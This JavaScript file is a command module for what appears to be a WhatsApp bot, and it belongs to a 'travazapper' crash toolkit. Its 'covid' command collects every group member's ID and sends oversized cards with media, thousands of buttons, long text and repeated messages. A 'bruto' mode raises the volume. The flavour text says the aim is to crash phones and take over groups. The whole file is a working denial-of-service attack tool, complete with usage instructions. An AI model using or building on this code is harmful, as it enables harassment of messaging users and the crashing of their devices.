import { PREFIX, BOT_NAME } from "../../../config.js";
import { executarTrava, limite, disparar } from "../../../utils/travaLib.js";

const FRASES = [
  "domina o grupo",
  "infectou o chat inteiro",
  "não tem cura",
  "o grupo não volta mais",
  "resistiu ao rebaixamento",
  "derrubou o aparelho",
];

const mod = {
  slug: "covid",
  nome: "covid 19",
  async run(sock, jid, opts = {}) {
    const bruto = opts.bruto === "true";
    const frase = FRASES[Math.floor(Math.random() * FRASES.length)];

    let mentionedJids = [];
    if (jid.endsWith("@g.us")) {
      try {
        const meta = await sock.groupMetadata(jid);
        mentionedJids = (meta?.participants || [])
          .map((p) => p.id)
          .filter((id) => id && id !== sock.user?.id);
      } catch {
        mentionedJids = [];
      }
    }

    return disparar(sock, jid, {
      corpo: `🦠🧬☣️ ${BOT_NAME}\n🦟 ${frase}\n☠️ modo ${bruto ? "BRUTO" : "normal"}`,
      rodape: "🧫 travazapper — resistir é inútil 🩸",
      emoji: "☣️",
      botoes: limite(opts.botoes ?? opts.n, 1, 8000, bruto ? 4000 : 1200),
      chars: limite(opts.chars, 1, 20000, 2000),
      mensagens: limite(opts.mensagens ?? opts.rep, 1, 80, bruto ? 20 : 6),
      mencoes: limite(opts.mencoes, 0, 1200, bruto ? 1200 : 600),
      pausa: limite(opts.pausa, 60, 2000, bruto ? 120 : 250),
      midia: opts.midia === "false" ? false : true,
      lado: limite(opts.lado, 1024, 65535, 16384),
      mentionedJids,
    });
  },
};

export default {
  name: "covid",
  description: "Travazapper pesado: cartões com mídia, menções e milhares de botões.",
  commands: ["covid", "trava-covid"],
  usage: `${PREFIX}trava covid --bruto (ou --botoes 2000 --mensagens 10)`,
  handle: (ctx) => executarTrava(ctx, mod),
};